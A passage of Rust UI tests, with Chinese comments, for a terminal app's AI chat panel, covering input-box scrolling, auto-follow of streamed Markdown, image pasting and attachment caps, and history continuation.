            source.contains("SelectionFormat::Plain"),
            "{file} 的正文要按看到的字复制"
        );
        assert!(
            !source.contains(concat!("SelectionFormat::", "Source")),
            "{file} 里不该再有按原文复制的选区"
        );
    }
}

// ---- U72：AI 输入框固定 / 可拖高度下框内滚动，不溢出盖住工具栏 ----

#[cfg(test)]
mod input_overflow_tests {
    use std::cell::Cell;
    use std::rc::Rc;

    use ::gpui::{
        AppContext as _, Bounds, Context, Entity, Modifiers, MouseButton, Pixels, Render,
        TestAppContext, VisualTestContext, Window, canvas, div, point, px, size,
    };
    use gpui_kit::component::button::Button;
    use gpui_kit::component::input::{Textarea, TextareaState};
    use gpui_kit::component::{h_flex, v_flex};
    use gpui_kit::{ParentElement, Styled};

    use crate::main_window::bar_height;

    struct ComposerHarness {
        input: Entity<TextareaState>,
        height: f32,
        input_bounds: Rc<Cell<Option<Bounds<Pixels>>>>,
        toolbar_bounds: Rc<Cell<Option<Bounds<Pixels>>>>,
        toolbar_clicks: Rc<Cell<usize>>,
    }

    impl Render for ComposerHarness {
        fn render(
            &mut self,
            _window: &mut Window,
            _cx: &mut Context<Self>,
        ) -> impl gpui::IntoElement {
            let input_cell = Rc::clone(&self.input_bounds);
            let toolbar_cell = Rc::clone(&self.toolbar_bounds);
            let clicks = Rc::clone(&self.toolbar_clicks);
            v_flex().w(px(360.0)).p_2().child(
                v_flex()
                    .w_full()
                    .overflow_hidden()
                    .border_1()
                    .child(
                        div()
                            .relative()
                            .w_full()
                            .child(
                                canvas(
                                    move |bounds, _, _| input_cell.set(Some(bounds)),
                                    |_, _, _, _| {},
                                )
                                .absolute()
                                .size_full(),
                            )
                            .child(
                                Textarea::new(&self.input)
                                    .w_full()
                                    .h(px(self.height))
                                    .overflow_hidden()
                                    .appearance(false)
                                    .bordered(false),
                            ),
                    )
                    .child(
                        h_flex()
                            .relative()
                            .w_full()
                            .h(px(32.0))
                            .items_center()
                            .child(
                                canvas(
                                    move |bounds, _, _| toolbar_cell.set(Some(bounds)),
                                    |_, _, _, _| {},
                                )
                                .absolute()
                                .size_full(),
                            )
                            .child(Button::new("test-toolbar-btn").label("Mode").on_click(
                                move |_, _, _| {
                                    clicks.set(clicks.get() + 1);
                                },
                            )),
                    ),
            )
        }
    }

    fn eight_lines() -> String {
        (1..=8)
            .map(|n| format!("line-{n}-abcdefghijklmno"))
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// 默认 75px 高度下输入 8 行：输入框不撑破高度、不盖住工具栏，超出部分框内滚动，
    /// 光标留在可视区内，点击最后一行文字中间能把光标落到那一行且不误点工具栏；
    /// 把输入框拖高到 220px 后，可视区随框高增大，能显示超过 4 行。
    #[::gpui::test]
    fn ai_composer_input_scrolls_inside_fixed_and_dragged_heights(cx: &mut TestAppContext) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let input_bounds = Rc::new(Cell::new(None));
        let toolbar_bounds = Rc::new(Cell::new(None));
        let toolbar_clicks = Rc::new(Cell::new(0));
        let mut input_entity = None;

        let window = cx.open_window(size(px(420.0), px(420.0)), |window, cx| {
            let input = cx.new(|cx| {
                TextareaState::new(window, cx)
                    .placeholder("placeholder")
                    .submit_on_enter(true)
            });
            input_entity = Some(input.clone());
            ComposerHarness {
                input,
                height: bar_height::AI_INPUT_DEFAULT,
                input_bounds: Rc::clone(&input_bounds),
                toolbar_bounds: Rc::clone(&toolbar_bounds),
                toolbar_clicks: Rc::clone(&toolbar_clicks),
            }
        });
        let input = input_entity.expect("input");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);

        // 模拟粘贴/输入 8 行（光标留在第 8 行末尾）并聚焦。
        vcx.update(|window, cx| {
            input.update(cx, |state, cx| {
                state.focus(window, cx);
                state.insert(eight_lines(), window, cx);
            });
        });
        vcx.run_until_parked();
        // 再渲染一帧以应用自动滚动后的位置。
        let _ = vcx.refresh();
        vcx.run_until_parked();

        let in_rect = input_bounds.get().expect("量到输入框区域");
        let bar_rect = toolbar_bounds.get().expect("量到工具栏区域");
        assert!(
            (f32::from(in_rect.size.height) - bar_height::AI_INPUT_DEFAULT).abs() <= 1.0,
            "输入框高度应严格等于 75px，实际 {:?}",
            in_rect.size.height
        );
        assert!(
            in_rect.bottom() <= bar_rect.top() + px(0.5),
            "输入框底边 {:?} 不得压进工具栏顶边 {:?}",
            in_rect.bottom(),
            bar_rect.top()
        );

        let (scroll_75, caret_75) = vcx.read(|cx| {
            let state = input.read(cx);
            (state.scroll_offset(), state.cursor_layout())
        });
        assert!(
            scroll_75.y < px(0.0),
            "8 行文本在 75px 框里应向下滚动，scroll_offset = {scroll_75:?}"
        );
        let (caret_rect, line_h) = caret_75.expect("聚焦时应量到光标位置");
        let caret_top = caret_rect.top() + scroll_75.y;
        let caret_bottom = caret_rect.bottom() + scroll_75.y;
        assert!(
            caret_top >= in_rect.top() - px(1.0) && caret_bottom <= in_rect.bottom() + px(1.0),
            "滚后光标 [{caret_top:?}, {caret_bottom:?}] 应完整落在输入框 {:?} 内（不被工具栏挡住）",
            in_rect
        );

        // 点最后一行可见文字中间：光标应落到第 8 行（0-based = 7）中间，且不点中工具栏。
        let click_pt = point(in_rect.left() + px(48.0), (caret_top + caret_bottom) * 0.5);
        vcx.simulate_mouse_move(click_pt, None, Modifiers::default());
        vcx.simulate_mouse_down(click_pt, MouseButton::Left, Modifiers::default());
        vcx.simulate_mouse_up(click_pt, MouseButton::Left, Modifiers::default());
        vcx.run_until_parked();

        assert_eq!(toolbar_clicks.get(), 0, "点最后一行文字不得点中下方工具栏");
        let pos = vcx.read(|cx| input.read(cx).cursor_position());
        assert_eq!(pos.line, 7, "点击最后一行应把光标落到第 8 行，实际 {pos:?}");
        assert!(
            pos.character > 0 && pos.character < 20,
            "点在行中段光标应落在行中间，实际 {pos:?}"
        );

        // 拖高输入框到 220px：可视区跟着变高，8 行全部放得下（不再被 4 行封顶）。
        let dragged_h = 220.0;
        let _ = window.update(&mut vcx, |view, _window, cx| {
            view.height = dragged_h;
            cx.notify();
        });
        vcx.run_until_parked();
        let _ = vcx.refresh();
        vcx.run_until_parked();

        let tall_rect = input_bounds.get().expect("量到拖高后的输入框");
        let tall_bar = toolbar_bounds.get().expect("量到拖高后的工具栏");
        assert!(
            (f32::from(tall_rect.size.height) - dragged_h).abs() <= 1.0,
            "拖高后输入框高度应等于 {dragged_h}px，实际 {:?}",
            tall_rect.size.height
        );
        assert!(
            tall_rect.bottom() <= tall_bar.top() + px(0.5),
            "拖高后输入框底边仍不得压进工具栏"
        );
        let visible_rows = (f32::from(tall_rect.size.height) / f32::from(line_h)).floor() as usize;
        assert!(
            visible_rows > 4,
            "拖高到 {dragged_h}px 后可见行数应大于 4，实际 {visible_rows}"
        );
    }

    /// 独立 AI 窗口固定 72px 高度下输入 8 行：同样不溢出、框内滚动且光标可见。
    #[::gpui::test]
    fn standalone_window_input_scrolls_inside_72px_height(cx: &mut TestAppContext) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let input_bounds = Rc::new(Cell::new(None));
        let toolbar_bounds = Rc::new(Cell::new(None));
        let toolbar_clicks = Rc::new(Cell::new(0));
        let mut input_entity = None;

        let window = cx.open_window(size(px(500.0), px(300.0)), |window, cx| {
            let input = cx.new(|cx| {
                TextareaState::new(window, cx)
                    .placeholder("placeholder")
                    .submit_on_enter(true)
            });
            input_entity = Some(input.clone());
            ComposerHarness {
                input,
                height: 72.0,
                input_bounds: Rc::clone(&input_bounds),
                toolbar_bounds: Rc::clone(&toolbar_bounds),
                toolbar_clicks: Rc::clone(&toolbar_clicks),
            }
        });
        let input = input_entity.expect("input");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);

        vcx.update(|window, cx| {
            input.update(cx, |state, cx| {
                state.focus(window, cx);
                state.insert(eight_lines(), window, cx);
            });
        });
        vcx.run_until_parked();
        let _ = vcx.refresh();
        vcx.run_until_parked();

        let in_rect = input_bounds.get().expect("量到输入框区域");
        let bar_rect = toolbar_bounds.get().expect("量到下方区域");
        assert!((f32::from(in_rect.size.height) - 72.0).abs() <= 1.0);
        assert!(in_rect.bottom() <= bar_rect.top() + px(0.5));
        let (scroll, caret) = vcx.read(|cx| {
            let state = input.read(cx);
            (state.scroll_offset(), state.cursor_layout())
        });
        assert!(scroll.y < px(0.0), "72px 框输入 8 行应滚动");
        let (caret_rect, _) = caret.expect("光标位置");
        let caret_top = caret_rect.top() + scroll.y;
        let caret_bottom = caret_rect.bottom() + scroll.y;
        assert!(
            caret_top >= in_rect.top() - px(1.0) && caret_bottom <= in_rect.bottom() + px(1.0),
            "独立窗口滚后光标 [{caret_top:?}, {caret_bottom:?}] 应留在 72px 框 {:?} 内",
            in_rect
        );
    }

    /// 队列编辑框用 `auto_grow(1, 4)` 且没有固定高度：长到 4 行后把下方按钮往下推、自身框内滚动，不会盖住按钮。
    #[::gpui::test]
    fn queue_edit_auto_grow_without_fixed_height_does_not_overlap_buttons(cx: &mut TestAppContext) {
        struct QueueEditHarness {
            input: Entity<TextareaState>,
            input_bounds: Rc<Cell<Option<Bounds<Pixels>>>>,
            buttons_bounds: Rc<Cell<Option<Bounds<Pixels>>>>,
        }
        impl Render for QueueEditHarness {
            fn render(
                &mut self,
                _window: &mut Window,
                _cx: &mut Context<Self>,
            ) -> impl gpui::IntoElement {
                let in_cell = Rc::clone(&self.input_bounds);
                let btn_cell = Rc::clone(&self.buttons_bounds);
                v_flex()
                    .w(px(360.0))
                    .gap_1()
                    .child(
                        div()
                            .relative()
                            .w_full()
                            .child(
                                canvas(
                                    move |bounds, _, _| in_cell.set(Some(bounds)),
                                    |_, _, _, _| {},
                                )
                                .absolute()
                                .size_full(),
                            )
                            .child(Textarea::new(&self.input).w_full()),
                    )
                    .child(
                        h_flex()
                            .relative()
                            .h(px(28.0))
                            .child(
                                canvas(
                                    move |bounds, _, _| btn_cell.set(Some(bounds)),
                                    |_, _, _, _| {},
                                )
                                .absolute()
                                .size_full(),
                            )
                            .child(Button::new("q-save").label("Save")),
                    )
            }
        }

        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let input_bounds = Rc::new(Cell::new(None));
        let buttons_bounds = Rc::new(Cell::new(None));
        let mut input_entity = None;

        let window = cx.open_window(size(px(420.0), px(360.0)), |window, cx| {
            let input = cx.new(|cx| TextareaState::new(window, cx).auto_grow(1, 4));
            input_entity = Some(input.clone());
            QueueEditHarness {
                input,
                input_bounds: Rc::clone(&input_bounds),
                buttons_bounds: Rc::clone(&buttons_bounds),
            }
        });
        let input = input_entity.expect("input");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);

        vcx.update(|window, cx| {
            input.update(cx, |state, cx| {
                state.focus(window, cx);
                state.insert(eight_lines(), window, cx);
            });
        });
        vcx.run_until_parked();
        let _ = vcx.refresh();
        vcx.run_until_parked();

        let in_rect = input_bounds.get().expect("输入框区域");
        let btn_rect = buttons_bounds.get().expect("按钮区域");
        assert!(
            in_rect.bottom() <= btn_rect.top() + px(0.5),
            "队列编辑框底边 {:?} 不得压进保存/取消按钮顶边 {:?}",
            in_rect.bottom(),
            btn_rect.top()
        );
        let scroll = vcx.read(|cx| input.read(cx).scroll_offset());
        assert!(scroll.y < px(0.0), "超过 4 行后队列编辑框应在框内滚动");
    }

    fn u76_sample_chunks() -> [&'static str; 6] {
        [
            "下面按步骤分析当前主机的运行状况：\n\n",
            "### 1. CPU 与负载\n\n- 最近 1 分钟负载偏高，需要检查后台任务和磁盘 IO。\n- 可以通过 `vmstat 1 5` 观察 `wa` 与 `r` 列变化。\n\n",
            "### 2. 排查脚本\n\n```bash\n#!/usr/bin/env bash\nset -euo pipefail\nuptime\ndf -h\nfree -m\nps aux --sort=-%cpu | head -n 15\nss -tlnp\n```\n\n",
            "### 3. 内存与交换区\n\n- 如果 `available` 持续低于 10%，检查缓存与常驻进程。\n- 查看 `dmesg -T | grep -i oom` 确认是否触发过 OOM Killer。\n\n",
            "### 4. 网络连接\n\n- 统计各状态连接数，排查 `TIME_WAIT` 或 `CLOSE_WAIT` 堆积。\n- 必要时抓包确认上游响应耗时。\n\n",
            "### 5. 结论\n\n以上命令均为只读检查，确认定位后再决定是否重启服务。\n",
        ]
    }

    fn u76_stream_chunk(
        vcx: &mut VisualTestContext,
        chat: &::gpui::Entity<crate::agent_chat::AgentChatDemo>,
        chunk: &str,
    ) {
        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                this.chat
                    .apply_agent_event(zeeterm_core::ai::agent::AgentEvent::TextDelta {
                        text: chunk.to_owned(),
                    });
                this.scroll_if_following();
                cx.notify();
            });
        });
        // Frame A（异步 Markdown 仍在后台解析）+ 等待解析完成后 Frame B。
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();
    }

    fn u76_wheel(
        vcx: &mut VisualTestContext,
        chat: &::gpui::Entity<crate::agent_chat::AgentChatDemo>,
        delta_y: f32,
    ) {
        let center = vcx.read(|cx| chat.read(cx).scroll.bounds().center());
        vcx.simulate_event(::gpui::ScrollEvent {
            position: center,
            delta: ::gpui::ScrollDelta::Pixels(::gpui::point(px(0.0), px(delta_y))),
            modifiers: ::gpui::Modifiers::default(),
            touch_phase: ::gpui::TouchPhase::Moved,
            source: ::gpui::ScrollSource::Pointer,
        });
        vcx.run_until_parked();
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();
    }

    #[::gpui::test]
    fn u76_embedded_streaming_markdown_stays_pinned_at_bottom(cx: &mut TestAppContext) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let mut chat_entity = None;
        let window = cx.open_window(size(px(360.0), px(320.0)), |window, cx| {
            let mut demo = crate::agent_chat::AgentChatDemo::new_embedded(window, cx, 75.0);
            demo.real = false;
            chat_entity = Some(cx.entity());
            demo
        });
        let chat = chat_entity.expect("chat");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);
        vcx.run_until_parked();
        let _ = vcx.refresh();

        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                this.chat.start_real_turn("请分析系统状态并给出排查脚本");
                this.jump_to_bottom();
                cx.notify();
            });
        });
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();

        for (step, chunk) in u76_sample_chunks().iter().enumerate() {
            u76_stream_chunk(&mut vcx, &chat, chunk);
            let (following, show_btn, off, max) = vcx.read(|cx| {
                let d = chat.read(cx);
                (
                    d.is_following_bottom(),
                    d.show_back_to_bottom(),
                    f32::from(d.scroll.offset().y),
                    f32::from(d.scroll.max_offset().y),
                )
            });
            let gap = (off + max).abs();
            assert!(following, "step {step} 流式异步长高不能取消自动跟随");
            assert!(!show_btn, "step {step} 跟随在底部时不应显示回到底部按钮");
            assert!(
                gap <= 1.0,
                "step {step} 异步 Markdown 解析完成后应贴在最底（off={off:.1}, max={max:.1}, gap={gap:.1}）"
            );
        }

        let max_after_stream = vcx.read(|cx| f32::from(chat.read(cx).scroll.max_offset().y));
        assert!(max_after_stream > 200.0, "应有明显溢出滚动量");

        // 拉高输入框（视口变矮、max_y 增大）也不得取消跟随，且仍贴底。
        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                if let Some(embed) = this.embed.as_mut() {
                    embed.input_height = 140.0;
                }
                cx.notify();
            });
        });
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();
        let (following, off, max) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(following, "拉高输入框不应打断自动跟底");
        assert!(
            (off + max).abs() <= 1.0,
            "拉高输入框后仍应贴在最底（off={off:.1}, max={max:.1}）"
        );
    }

    #[::gpui::test]
    fn u76_embedded_scroll_up_detaches_without_snap_back_and_resumes_on_actions(
        cx: &mut TestAppContext,
    ) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let mut chat_entity = None;
        let window = cx.open_window(size(px(360.0), px(320.0)), |window, cx| {
            let mut demo = crate::agent_chat::AgentChatDemo::new_embedded(window, cx, 75.0);
            demo.real = false;
            chat_entity = Some(cx.entity());
            demo
        });
        let chat = chat_entity.expect("chat");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);
        vcx.run_until_parked();
        let _ = vcx.refresh();

        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                this.chat.start_real_turn("先流式输出前面几段");
                this.jump_to_bottom();
                cx.notify();
            });
        });
        let _ = vcx.refresh();
        for chunk in &u76_sample_chunks()[..4] {
            u76_stream_chunk(&mut vcx, &chat, chunk);
        }

        // 用户向上滚轮 140px：立即退出跟随，出现「回到底部」。
        u76_wheel(&mut vcx, &chat, 140.0);
        let (following, show_btn, detached_off, max_before) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                d.show_back_to_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(!following, "用户主动上滚后必须停止自动跟随");
        assert!(show_btn, "上滚离开底部后应显示回到底部按钮");
        assert!(
            (detached_off + max_before).abs() >= 24.0,
            "滚动位置应真正离开底部（off={detached_off:.1}, max={max_before:.1}）"
        );

        // AI 继续流式输出后面两段：绝不把用户拉回底部。
        for chunk in &u76_sample_chunks()[4..] {
            u76_stream_chunk(&mut vcx, &chat, chunk);
        }
        let (following_after, show_btn_after, off_after, max_after) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                d.show_back_to_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(max_after > max_before + 50.0, "后续流式输出确实撑高了内容");
        assert!(!following_after, "后续流式输出不能重新打开跟随");
        assert!(show_btn_after, "回到底部按钮应继续可见");
        assert!(
            (off_after - detached_off).abs() <= 1.0,
            "后续输出不得把用户拉回底部（expected={detached_off:.1}, got={off_after:.1}）"
        );

        // 点击「回到底部」同等操作（jump_to_bottom）：立刻回底并恢复跟随。
        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                this.jump_to_bottom();
                cx.notify();
            });
        });
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();
        let (following_jump, show_btn_jump, off_jump, max_jump) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                d.show_back_to_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(following_jump, "回到底部后应恢复跟随");
        assert!(!show_btn_jump, "回到底部后按钮应消失");
        assert!((off_jump + max_jump).abs() <= 1.0, "应贴在最底");

        // 再次上滚脱离，然后向下滚回底部附近：自动恢复跟随。
        u76_wheel(&mut vcx, &chat, 120.0);
        assert!(!vcx.read(|cx| chat.read(cx).is_following_bottom()));
        u76_wheel(&mut vcx, &chat, -160.0);
        let (following_back, show_btn_back) = vcx.read(|cx| {
            let d = chat.read(cx);
            (d.is_following_bottom(), d.show_back_to_bottom())
        });
        assert!(following_back, "滚回底部附近应自动恢复跟随");
        assert!(!show_btn_back, "滚回底部附近后按钮应消失");

        // 再次上滚脱离，然后用户发一条新消息：应恢复跟随并贴底。
        u76_wheel(&mut vcx, &chat, 120.0);
        assert!(!vcx.read(|cx| chat.read(cx).is_following_bottom()));
        vcx.update(|window, cx| {
            chat.update(cx, |this, cx| {
                this.chat.finish_real_turn();
                this.input
                    .update(cx, |s, cx| s.set_value("再查一下磁盘", window, cx));
                this.send(window, cx);
            });
        });
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();
        let (following_send, off_send, max_send) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(following_send, "发送新消息必须恢复跟随");
        assert!((off_send + max_send).abs() <= 1.0, "发送新消息后应贴在最底");
    }

    #[::gpui::test]
    fn u76_standalone_window_shares_follow_scroll_and_back_to_bottom(cx: &mut TestAppContext) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let mut chat_entity = None;
        let window = cx.open_window(size(px(460.0), px(340.0)), |window, cx| {
            let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
            demo.real = false;
            chat_entity = Some(cx.entity());
            demo
        });
        let chat = chat_entity.expect("chat");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);
        vcx.run_until_parked();
        let _ = vcx.refresh();

        vcx.update(|_window, cx| {
            chat.update(cx, |this, cx| {
                this.chat.start_real_turn("独立窗口流式测试");
                this.jump_to_bottom();
                cx.notify();
            });
        });
        let _ = vcx.refresh();
        for chunk in &u76_sample_chunks()[..4] {
            u76_stream_chunk(&mut vcx, &chat, chunk);
        }
        let (following, off, max) = vcx.read(|cx| {
            let d = chat.read(cx);
            (
                d.is_following_bottom(),
                f32::from(d.scroll.offset().y),
                f32::from(d.scroll.max_offset().y),
            )
        });
        assert!(following && (off + max).abs() <= 1.0, "独立窗口流式应贴底");

        // 独立窗口向上滚动同样停止跟随并显示回到底部，后续输出不再强拉回底。
        u76_wheel(&mut vcx, &chat, 140.0);
        let detached_off = vcx.read(|cx| f32::from(chat.read(cx).scroll.offset().y));
        assert!(!vcx.read(|cx| chat.read(cx).is_following_bottom()));
        assert!(vcx.read(|cx| chat.read(cx).show_back_to_bottom()));

        for chunk in &u76_sample_chunks()[4..] {
            u76_stream_chunk(&mut vcx, &chat, chunk);
        }
        let (still_detached, off_after) = vcx.read(|cx| {
            let d = chat.read(cx);
            (!d.is_following_bottom(), f32::from(d.scroll.offset().y))
        });
        assert!(still_detached, "独立窗口上滚后不能被新输出强拉回底");
        assert!((off_after - detached_off).abs() <= 1.0);
    }

    #[::gpui::test]
    fn u76_input_resize_grip_is_visible_and_does_not_overlap_conversation(cx: &mut TestAppContext) {
        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let mut chat_entity = None;
        let window = cx.open_window(size(px(360.0), px(420.0)), |window, cx| {
            let mut demo = crate::agent_chat::AgentChatDemo::new_embedded(window, cx, 75.0);
            demo.real = false;
            chat_entity = Some(cx.entity());
            demo
        });
        let chat = chat_entity.expect("chat");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);
        vcx.run_until_parked();
        let _ = vcx.refresh();
        vcx.run_until_parked();
        let _ = vcx.refresh();

        let (msg_bounds, grip_bounds) = vcx.read(|cx| {
            let d = chat.read(cx);
            (d.scroll.bounds(), d.dev_resize_grip_bounds())
        });
        let grip = grip_bounds.expect("应渲染可见的输入框拖动把手");
        assert!(
            f32::from(grip.size.height) >= 8.0,
            "拖动把手竖向命中高度应充足（got {:?}）",
            grip.size.height
        );
        assert!(
            f32::from(grip.size.width) >= 120.0,
            "拖动把手应覆盖输入区顶边（got {:?}）",
            grip.size.width
        );
        assert!(
            grip.top() >= msg_bounds.bottom() - px(0.5),
            "拖动把手顶边 {:?} 不得压住上方对话区底边 {:?}",
            grip.top(),
            msg_bounds.bottom()
        );
    }

    #[::gpui::test]
    fn paste_action_on_textarea_attaches_image_without_inserting_path_text(
        cx: &mut TestAppContext,
    ) {
        use ::gpui::{ClipboardEntry, ClipboardItem, ExternalPaths};

        cx.update(|cx| {
            gpui_kit::init(cx);
            crate::settings_store::AppSettings::init_for_test(cx);
        });
        let dir = tempfile::tempdir().expect("tempdir");
        let shot = dir.path().join("screen.png");
        let img = image::RgbaImage::from_pixel(2, 2, image::Rgba([10, 20, 30, 255]));
        let mut png_bytes = Vec::new();
        image::DynamicImage::ImageRgba8(img)
            .write_to(
                &mut std::io::Cursor::new(&mut png_bytes),
                image::ImageFormat::Png,
            )
            .expect("encode png");
        std::fs::write(&shot, &png_bytes).expect("write png");

        let mut chat_entity = None;
        let window = cx.open_window(size(px(460.0), px(340.0)), |window, cx| {
            let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
            demo.real = false;
            let focus = demo.input_focus_handle(cx);
            window.focus(&focus, cx);
            chat_entity = Some(cx.entity());
            demo
        });
        let chat = chat_entity.expect("chat");
        let mut vcx = VisualTestContext::from_window(window.into(), cx);
        vcx.run_until_parked();
        let _ = vcx.refresh();

        // 复制了本地图片文件（同时走快捷键与右键菜单「粘贴」的 `gpui_base::input::Paste`）：
        // 必须收进 `pending_images`，且不得把本地路径当作纯文本塞进输入框。
        vcx.write_to_clipboard(ClipboardItem {
            entries: vec![ClipboardEntry::ExternalPaths(ExternalPaths(
                vec![shot].into(),
            ))],
        });
        vcx.dispatch_action(gpui_kit::base::input::Paste);
        vcx.run_until_parked();
        let _ = vcx.refresh();

        let (attached, text) = vcx.read(|cx| {
            let d = chat.read(cx);
            (d.pending_images.len(), d.input.read(cx).value().to_string())
        });
        assert_eq!(attached, 1, "Paste 动作应把图片加入待发附件");
        assert!(
            text.is_empty(),
            "不得把图片本地文件路径当普通文字粘进输入框（got {text:?}）"
        );
    }
}

#[test]
fn pending_images_are_capped_and_overflow_is_reported() {
    use crate::clipboard_image::{MAX_CHAT_IMAGES, PastedImage};

    let make = |n: u8| PastedImage {
        mime: "image/png".to_owned(),
        ext: "png",
        bytes: vec![n],
        name: None,
    };
    let mut pending = Vec::new();
    let overflow =
        super::actions::append_pending_images_capped(&mut pending, vec![make(1), make(2), make(3)]);
    assert_eq!(overflow, 0);
    assert_eq!(pending.len(), 3);

    let overflow = super::actions::append_pending_images_capped(
        &mut pending,
        vec![make(4), make(5), make(6), make(7)],
    );
    assert_eq!(pending.len(), MAX_CHAT_IMAGES);
    assert_eq!(overflow, 2);
}

#[test]
fn user_display_text_marks_image_attachments() {
    assert_eq!(super::session::user_display_text("  你好  ", 0), "你好");

    let one_only = super::session::user_display_text("   ", 1);
    assert!(one_only.contains("图片") || one_only.contains("Image"));

    let two_with_text = super::session::user_display_text("帮我看报错", 2);
    assert!(two_with_text.contains("2"));
    assert!(two_with_text.ends_with("\n帮我看报错"));
}

/// 串行化共享 `ZEETERM_DATA_DIR` 历史目录的测试，避免 `store.clear()` 在并行测试里清掉别的用例刚写的文件。
fn history_dir_test_guard() -> std::sync::MutexGuard<'static, ()> {
    static LOCK: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    LOCK.get_or_init(|| std::sync::Mutex::new(()))
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner())
}

/// U79 A1：A 对话贴了图片并正在编辑排队消息后：
/// - 续接一个不能续接的历史失败（留在 A）：图片原封不动；
/// - 续接有效历史 B 成功：pending_images / unsent_images / queue_edit 全部清空；
/// - A 之前启动失败的迟到结果不会把 A 的图片放回 B。
#[gpui::test]
fn continuing_history_clears_images_only_on_success_and_blocks_stale_restore(
    cx: &mut gpui::TestAppContext,
) {
    use super::{HistoryDraft, HistoryMessage, HistoryStore};
    use crate::clipboard_image::PastedImage;
    use gpui::AppContext as _;
    use gpui_kit::component::input::TextareaState;

    if std::env::var_os("ZEETERM_DATA_DIR").is_none() {
        return;
    }
    let _guard = history_dir_test_guard();
    let store = HistoryStore::new(&crate::settings::data_dir());
    let id_b = super::history::allocate_history_id();
    let id_c = super::history::allocate_history_id();
    // B：有 session_id，可续接。
    let draft_b = HistoryDraft {
        id: id_b.clone(),
        host_label: Some("web-1".to_owned()),
        anchor: None,
        usage: None,
        messages: vec![HistoryMessage::User {
            text: "hello B".to_owned(),
        }],
    };
    store
        .save(
            AgentKind::Claude.id(),
            draft_b,
            Some("sess-b".to_owned()),
            &[],
            1_000,
        )
        .expect("save B");
    // C：没有 session_id，不可续接。
    let draft_c = HistoryDraft {
        id: id_c.clone(),
        host_label: Some("web-1".to_owned()),
        anchor: None,
        usage: None,
        messages: vec![HistoryMessage::User {
            text: "hello C".to_owned(),
        }],
    };
    store
        .save(AgentKind::Claude.id(), draft_c, None, &[], 2_000)
        .expect("save C");

    let make_img = |n: u8| PastedImage {
        mime: "image/png".to_owned(),
        ext: "png",
        bytes: vec![n; 8],
        name: Some(format!("a-{n}.png")),
    };

    cx.update(|cx| {
        gpui_kit::init(cx);
        crate::settings_store::AppSettings::init_for_test(cx);
    });
    let window = cx.add_window(|window, cx| {
        let mut demo = crate::agent_chat::AgentChatDemo::new(window, cx);
        demo.real = true;
        demo.agent = AgentKind::Claude;
        demo
    });
    window
        .update(cx, |demo, window, cx| {
            demo.pending_images = vec![make_img(1)];
            demo.unsent_images = vec![make_img(2)];
            let (stale_turn, _cancel) = demo.begin_start();
            // 1. 续接 C（无 session_id）失败：仍留在 A，图片必须都在。
            demo.continue_history(&id_c, cx);
            assert_eq!(demo.pending_images.len(), 1, "续接失败不能清待发图片");
            assert_eq!(demo.unsent_images.len(), 1, "续接失败不能清未发图片");

            // 2. 续接 B 成功：A 的 pending_images、unsent_images、queue_edit 全部清空。
            let edit_state = cx.new(|cx| TextareaState::new(window, cx));
            demo.queue_edit = Some((1, edit_state));
            demo.continue_history(&id_b, cx);
            assert!(
                demo.pending_images.is_empty(),
                "切到 B 后不能带着 A 的待发图片"
            );
            assert!(
                demo.unsent_images.is_empty(),
                "切到 B 后不能带着 A 的未发图片"
            );
            assert!(
                demo.queue_edit.is_none(),
                "切到 B 后不能留着 A 的队列编辑态"
            );

            // 3. A 之前的启动失败迟到：不能把旧图放回 B。
            let _ = demo.host_tx.send(super::session::HostEvent::StartFailed {
                turn: stale_turn,
                err: "old start failed".to_owned(),
            });
            demo.poll_host_events(cx);
            assert!(
